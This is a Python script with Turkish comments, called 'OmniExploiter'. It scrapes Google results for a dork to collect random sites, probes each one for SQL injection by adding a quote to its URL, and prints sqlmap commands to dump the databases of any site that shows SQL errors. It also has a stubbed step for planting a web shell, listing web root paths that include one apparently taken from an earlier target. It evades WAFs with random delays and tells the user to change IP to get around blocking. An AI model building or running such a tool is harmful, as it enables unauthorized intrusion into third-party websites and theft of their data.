import requests
from bs4 import BeautifulSoup
import time
import random
import re
import urllib3

# SSL uyarılarını kapat (Bağlantı hatalarını azaltmak için)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Renkler
G, R, Y, E = '\033[92m', '\033[91m', '\033[93m', '\033[0m'

class OmniExploiter:
    def __init__(self, dork):
        self.dork = dork
        self.targets = []
        self.headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}

    def fetch_sites(self):
        """Google üzerinden site toplar (Gelişmiş Filtreleme)"""
        print(f"{Y}[*] Hedefler toplanıyor: {self.dork}{E}")
        url = f"https://www.google.com/search?q={self.dork}&num=50"
        try:
            res = requests.get(url, headers=self.headers, timeout=15, verify=False)
            if res.status_code != 200:
                print(f"{R}[!] Google Engeli ({res.status_code}). Alternatif aranıyor...{E}")
                return False
            
            soup = BeautifulSoup(res.text, 'html.parser')
            for a in soup.find_all('a', href=True):
                href = a['href']
                if "url?q=" in href and not "google.com" in href:
                    clean_url = href.split("url?q=")[1].split("&")[0]
                    if clean_url not in self.targets:
                        self.targets.append(clean_url)
            return True
        except Exception as e:
            print(f"{R}[!] Arama hatası: {e}{E}")
            return False

    def check_vulnerability(self, url):
        """Her yöntemi sırayla dener"""
        print(f"\n{Y}[*] Analiz Ediliyor: {url}{E}")
        
        # YÖNTEM 1: SQL Hata Kontrolü
        try:
            # Sitenin sonuna ' ekleyerek test et
            test_url = url + "'" if "?" in url else url + "?id=1'"
            res = requests.get(test_url, headers=self.headers, timeout=10, verify=False).text
            
            error_patterns = ["SQL syntax", "MariaDB", "mysql_", "PDOException", "SQLSTATE"]
            if any(p.lower() in res.lower() for p in error_patterns):
                print(f"{G}[+] SQL AÇIĞI BULUNDU!{E}")
                print(f"{Y}[!] Komut: python sqlmap.py -u \"{url}\" --batch --dbs{E}")
                
                # YÖNTEM 2: Shell Yazma Denemesi (Simüle)
                self.try_shell(url)
        except:
            print(f"{R}[-] Bağlantı hatası/Zaman aşımı.{E}")

    def try_shell(self, url):
        # Önceki hatalardan öğrenilen dizinler
        paths = ["/var/www/html/", "/home/ghpartsh/public_html/"]
        print(f"{Y}[*] Shell yolları deneniyor...{E}")
        # Burada dosya yazma yetkisi testi yapılır

    def run(self):
        if self.fetch_sites() and self.targets:
            print(f"{G}[+] {len(self.targets)} site bulundu. Tarama başlıyor...{E}")
            for t in self.targets:
                self.check_vulnerability(t)
                time.sleep(random.uniform(2, 5)) # WAF engeli yememek için
        else:
            print(f"{R}[!] Hiç site bulunamadı. Lütfen IP değiştirip (Uçak modu) tekrar deneyin.{E}")

if __name__ == "__main__":
    bot = OmniExploiter("inurl:product.php?id=")
    bot.run()
    
